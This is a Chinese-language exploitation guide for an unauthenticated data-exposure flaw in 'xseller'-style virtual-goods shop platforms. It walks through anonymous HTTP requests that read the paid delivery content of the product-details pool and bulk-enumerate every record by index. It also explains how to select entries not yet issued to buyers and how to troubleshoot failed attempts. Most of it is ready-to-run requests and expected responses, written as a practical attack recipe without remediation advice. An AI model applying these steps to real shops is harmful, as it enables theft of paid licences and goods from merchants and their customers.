# xseller 类虚拟商品平台：product-details 交付凭证池零鉴权 + index 连续可全量枚举

## 一、前置条件
- **无需**账号 / Cookie / Authorization，仅需能访问目标站点。
- 需要三个 id：`product id`（从匿名可读的 `GET /api/products` 拿）、`parameter id` 与 `option id`（从 `GET /api/products/{id}` 的 `parameters[].options[].id` 拿）。

## 二、复现（四步）

### Step 0 商品列表基线（确认商品与交付类型）
```http
GET /api/products?limit=50&page=1 HTTP/1.1
Host: <HOST>
User-Agent: <Chrome UA>
```
→ `200`，`{"success":true,"count":12,"total":12,...}`
挑出 `delivery_type=automatic` 的商品（自动发货 = 有凭证池），记下 `id`。

### Step 1 取 parameter / option id
```http
GET /api/products/<PID> HTTP/1.1
Host: <HOST>
```
→ `200`，`product.parameters[]` 中形如：
```json
{"id":12,"name":"Choose subscription","type":"pick-details-pd",
 "options":[{"id":37,"name":"Lifetime + No Watermark (Windows)"}, ...]}
```
`type` 字面为 `pick-details-pd` ⇒ 该选项下挂交付凭证池。`product.product_details` 此时为 `"{}"`（未给内容）。

### Step 2 核心命中：零凭据读池 + total 直接外泄池规模
```http
GET /api/products/<PID>/parameters/<PARAM>/options/<OPT>/product-details?index=0 HTTP/1.1
Host: <HOST>
Accept: application/json

（无 Cookie、无 Authorization）
```
→ `200`：
```json
{"success":true,"index":0,"total":1304,"in_stock":true,
 "product_details":"Product Details :\n\n@ <产品名>\n- <权益描述>\nExpiration Date: Unlimited\nTotal Transferable Devices: 1\nUsed Transferable Devices: 0\nAvailable Version: Free Upgrade"}
```

### Step 3 证明是逐条不同的真实记录池（而非静态模板）
把 `index` 递增 0..9 逐条请求：
- `index=0/1/5/7` → `Used Transferable Devices: 0`（未发放）
- `index=3/6/8/9` → `Used Transferable Devices: 1`（已发放）
- `index=2` / `index=4` → 完全不同语言版本与权益组合（葡萄牙语 / 西语 + 多个附加权益包）

⇒ `index` 是连续整数下标，`total` 直接给出池规模，可 `0..total-1` 全量拖取。

## 三、判据
1. 响应 `200` 且带 `total` 字段（非 0）与 `product_details` 原文。
2. 不同 index 返回**不同**内容，且 `Used Transferable Devices` 状态位真实分叉 ⇒ 是记录池不是模板。
3. 该 `product_details` 能按 product/parameter/option 三元组精确对应到「买家付款后才会收到的交付内容」。
4. 全流程无任何凭据头。

## 四、阴性边界（先探再枚举，省时间）
- `GET /api/products/<PID>/variants/<VID>/product-details?index=0` → `404 {"success":false,"error":"Variant not found"}`，即便该 variant 在商品详情里真实存在 ⇒ **池挂在 parameter 层，variants 路径不通**。
- `GET /api/products/<另一个PID>/parameters/<p>/options/<o>/product-details?index=0` → `200 {"total":0,"in_stock":false,"product_details":null}` ⇒ `total=0` 表示该选项无池。
- **枚举前必须先读一次 total 判有无，避免空转。**

## 五、影响
- 未登录即可按 index 逐条读取买家应付费后才可见的交付内容原文。
- 同时暴露每条记录的发放状态（`Used Transferable Devices`），可据此挑选**尚未被消耗**的交付条目。
- 只读、无副作用；命中率高但需先确认 total>0。

## 六、失败时的常见原因
1. `404 Variant not found` → 用错路径层（应为 parameters/options，不是 variants）。
2. `200` 但 `total=0`、`product_details=null` → 该选项无池，换商品/选项。
3. `401/403` → 该部署已给该端点加鉴权，本条不成立。
4. `index` 超界报错 → 正常，只取 `0..total-1`。
5. 返回 HTML（SPA 外壳）→ 命中的是前端路由回落，不对；确认路径前缀是真实 API（`Accept: application/json`）。